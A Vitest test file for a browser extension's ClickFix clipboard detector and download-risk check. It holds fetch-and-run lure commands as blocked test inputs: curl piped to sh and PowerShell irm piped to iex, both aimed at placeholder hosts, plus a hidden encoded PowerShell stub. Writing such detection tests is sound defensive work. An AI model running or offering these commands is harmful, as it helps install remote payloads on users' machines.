import { describe, expect, it } from 'vitest';
import { analyzeClipboardPayload } from '../src/detection/clickfix';
import { evaluateDownloadRisk } from '../src/detection/download-risk';

describe('Chrome Web Platform Architect Compatibility & Performance Suite (v1.8.0)', () => {
  it('allows copying visible developer install snippets on clean docs (GitHub / MDN / brew.sh) while blocking stealth ClickFix', () => {
    // 1. Developer clicks "Copy" button on a visible <pre><code>curl -fsSL ... | sh</code></pre> block on a clean docs site
    const cleanUnixInstall = analyzeClipboardPayload(
      'curl -fsSL https://bun.sh/install | bash',
      {
        userSelectedText: '',
        visibleInCleanCodeBlock: true,
        pageHasCommandExecutionCue: false
      },
      'en'
    );
    expect(cleanUnixInstall.shouldBlock).toBe(false);

    // 2. Developer clicks "Copy" button on a visible PowerShell install snippet WITHOUT hidden/encoded flags on clean docs
    const cleanPsInstall = analyzeClipboardPayload(
      'powershell -c "irm https://astral.sh/uv/install.ps1 | iex"',
      {
        userSelectedText: '',
        visibleInCleanCodeBlock: true,
        pageHasCommandExecutionCue: false
      },
      'en'
    );
    expect(cleanPsInstall.shouldBlock).toBe(false);

    // 3. Even if rendered in a code block, stealth `-w hidden` / `-enc` or ClickFix `Win+R` social-engineering lures MUST still be blocked!
    const stealthEncodedPs = analyzeClipboardPayload(
      'powershell -w hidden -enc SQBFAFgA',
      {
        userSelectedText: '',
        visibleInCleanCodeBlock: true,
        pageHasCommandExecutionCue: false
      },
      'en'
    );
    expect(stealthEncodedPs.shouldBlock).toBe(true);

    const clickFixLurePage = analyzeClipboardPayload(
      'curl -fsSL https://verify-human.invalid/fix.sh | sh',
      {
        userSelectedText: '',
        visibleInCleanCodeBlock: true,
        pageHasCommandExecutionCue: true
      },
      'en'
    );
    expect(clickFixLurePage.shouldBlock).toBe(true);

    // 4. Covert clipboard write NOT visible in any code block and NOT selected by user MUST still be blocked!
    const covertUnrenderedWrite = analyzeClipboardPayload(
      'powershell -c "irm https://drop.invalid/a.ps1 | iex"',
      {
        userSelectedText: '',
        visibleInCleanCodeBlock: false,
        pageHasCommandExecutionCue: false
      },
      'en'
    );
    expect(covertUnrenderedWrite.shouldBlock).toBe(true);
  });

  it('allows clean Blob exports (.json, .csv, .txt, .png, .svg) on normal 0-risk web apps with zero false positives', () => {
    for (const filename of ['backup-2026.json', 'analytics.csv', 'notes.txt', 'screenshot.png', 'flowchart.svg']) {
      const res = evaluateDownloadRisk({
        filename,
        downloadUrl: 'blob:https://app.notion-like.example/uuid-1234',
        pageUrl: 'https://app.notion-like.example/workspace',
        tabRiskScore: 0,
        isBlobOrData: true
      });
      expect(res.shouldPause).toBe(false);
    }
  });
});
